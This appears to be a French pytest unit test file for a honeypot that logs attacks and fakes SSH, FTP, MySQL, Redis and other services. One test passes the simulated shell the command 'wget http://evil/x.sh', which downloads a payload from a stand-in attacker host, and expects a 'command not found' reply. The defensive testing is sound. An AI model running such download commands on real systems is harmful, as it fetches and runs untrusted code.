"""Tests unitaires : logique locale, sans réseau."""
import json

import pytest

from src.core import config
from src.core.detecteur_payload import detecter_protocole
from src.core.gestionnaire_logs import enregistrer_attaque, formater_evenement
from src.services.honeypot_ssh import executer_commande_simulee


# ---------- gestionnaire_logs ----------

def test_formater_evenement_json_valide():
    evenement = formater_evenement("FTP_AUTH", "1.2.3.4", 4242, {"pass": "é\"x"})
    #l'événement doit pouvoir être sérialisé puis relu à l'identique
    relu = json.loads(json.dumps(evenement, ensure_ascii=False))
    assert relu["protocole"] == "FTP_AUTH"
    assert relu["ip_source"] == "1.2.3.4"
    assert relu["port_source"] == 4242
    assert relu["donnees"] == {"pass": "é\"x"}
    assert "horodatage" in relu


def test_enregistrer_attaque_ecrit_une_ligne_jsonl(tmp_path, monkeypatch):
    journal = tmp_path / "sous_dossier" / "events.jsonl"
    monkeypatch.setenv("LOG_FILE", str(journal))

    enregistrer_attaque("HTTP", "9.9.9.9", 1111, {"chemin": "/.env"})
    enregistrer_attaque("SSH_CMD", "9.9.9.9", 1112, {"commande": "id"})

    lignes = journal.read_text(encoding="utf-8").splitlines()
    assert len(lignes) == 2
    assert [json.loads(l)["protocole"] for l in lignes] == ["HTTP", "SSH_CMD"]


# ---------- config ----------

def test_port_service_lit_l_environnement(monkeypatch):
    monkeypatch.setenv("PORT_SSH", "2299")
    assert config.port_service("SSH") == 2299


def test_port_service_valeur_par_defaut(monkeypatch):
    monkeypatch.delenv("PORT_FTP", raising=False)
    assert config.port_service("FTP") == 2121


def test_hote_ecoute_par_defaut_toutes_interfaces(monkeypatch):
    monkeypatch.delenv("BIND_HOST", raising=False)
    #0.0.0.0 et non 127.0.0.1, sinon Docker ne peut pas router le trafic
    assert config.hote_ecoute() == "0.0.0.0"


def test_option_active(monkeypatch):
    monkeypatch.setenv("MUX_ENABLED", "false")
    assert config.option_active("MUX_ENABLED") is False
    monkeypatch.setenv("MUX_ENABLED", "True")
    assert config.option_active("MUX_ENABLED") is True


# ---------- détecteur de payload ----------

@pytest.mark.parametrize(
    "octets, attendu",
    [
        (b"SSH-2.0-OpenSSH_8.9\r\n", "SSH"),
        (b"GET /wp-login.php HTTP/1.1\r\nHost: x\r\n\r\n", "HTTP"),
        (b"POST /login HTTP/1.1\r\n", "HTTP"),
        (b"*1\r\n$4\r\nPING\r\n", "REDIS"),
        (b"INFO\r\n", "REDIS"),
        (b"USER anonymous\r\n", "FTP"),
        (b"AUTH TLS\r\n", "FTP"),
        (b"EHLO scanner.local\r\n", "SMTP"),
        (b"CAPA\r\n", "POP3"),
        (b"\x16\x03\x01\x02\x00\x01\x00", "TLS"),
        (b"\x03\x00\x00\x13\x0e\xe0\x00\x00\x00\x00\x00", "RDP"),
        (b"\xff\xfd\x18\xff\xfd\x20", "TELNET"),
        (b"\x00\x00\x00\x08\x04\xd2\x16\x2f", "POSTGRESQL"),
        (b"\x00\x00\x00\x08\x00\x03\x00\x00", "POSTGRESQL"),
        (b"\x30\x0c\x02\x01\x01\x60\x07\x02\x01\x03", "LDAP"),
    ],
)
def test_detecteur_reconnait_les_protocoles(octets, attendu):
    assert detecter_protocole(octets) == attendu


@pytest.mark.parametrize("octets", [b"", b"\x00\x01\x02\x03", b"bonjour tout le monde", b"HELLO"])
def test_detecteur_renvoie_none_si_inconnu(octets):
    assert detecter_protocole(octets) is None


def test_detecteur_insensible_a_la_casse_pour_les_commandes_texte():
    assert detecter_protocole(b"get / HTTP/1.0\r\n") == "HTTP"
    assert detecter_protocole(b"ping\r\n") == "REDIS"


# ---------- ssh simulé ----------

def test_ssh_simule_commande_connue_et_inconnue():
    assert executer_commande_simulee("whoami") == "root"
    assert "command not found" in executer_commande_simulee("wget http://evil/x.sh")


# ---------- paquets binaires ----------

def test_handshake_mysql_longueur_coherente():
    from src.services.honeypot_mysql import construire_erreur_acces, construire_handshake
    for paquet in (construire_handshake(), construire_erreur_acces("root", "1.2.3.4")):
        assert int.from_bytes(paquet[:3], "little") == len(paquet) - 4


def test_analyse_login_mysql():
    from src.services.honeypot_mysql import analyser_login
    contenu = (b"\x0d\xa2\x0a\x00" + b"\x00\x00\x00\x01" + b"\x21" + b"\x00" * 23
               + b"root\x00" + b"\x03abc" + b"mabase\x00")
    paquet = len(contenu).to_bytes(3, "little") + b"\x01" + contenu
    assert analyser_login(paquet) == {"utilisateur": "root", "hash_mot_de_passe": "616263", "base": "mabase"}


def test_analyse_login_mysql_paquet_tronque_ne_plante_pas():
    from src.services.honeypot_mysql import analyser_login
    assert analyser_login(b"\x20\x00\x00\x01\x85") == {}


def test_bannieres_generiques_en_octets():
    from src.services.honeypot_generique import SERVICES_TEXTE
    for nom, infos in SERVICES_TEXTE.items():
        assert isinstance(infos["banniere"], bytes), nom


def test_redis_decoupage_resp_et_inline():
    from src.services.honeypot_redis import decouper_commandes
    commandes, reste = decouper_commandes(b"*1\r\n$4\r\nPING\r\nSET a b\r\n*2\r\n$3\r\nGET")
    assert commandes == [["PING"], ["SET", "a", "b"]]
    assert reste == b"*2\r\n$3\r\nGET"  #commande incomplète gardée pour le prochain paquet


def test_limite_connexions_par_ip(monkeypatch):
    from src.core import serveur
    monkeypatch.setenv("MAX_CONNEXIONS_PAR_IP", "2")
    assert serveur._prendre_place("9.9.9.9") and serveur._prendre_place("9.9.9.9")
    assert not serveur._prendre_place("9.9.9.9")
    serveur._liberer_place("9.9.9.9")
    assert serveur._prendre_place("9.9.9.9")
    serveur._liberer_place("9.9.9.9")
    serveur._liberer_place("9.9.9.9")
